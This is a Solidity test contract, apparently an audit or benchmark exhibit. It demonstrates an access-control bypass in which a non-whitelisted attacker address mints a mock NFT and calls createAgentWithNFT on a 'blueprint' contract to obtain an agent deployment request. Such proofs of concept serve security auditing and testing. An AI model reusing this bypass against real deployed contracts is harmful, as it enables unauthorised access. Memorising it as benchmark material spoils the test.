// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        uint256 tokenId = 1;
        bytes32 pid = bytes32(uint256(0xCAFE));
        string memory proposal = "proposal";
        string memory serverURL = "https://example.com";

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, tokenId);
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker already whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            tokenId
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker became whitelisted");
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 1, "NFT not marked used");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
    }
}
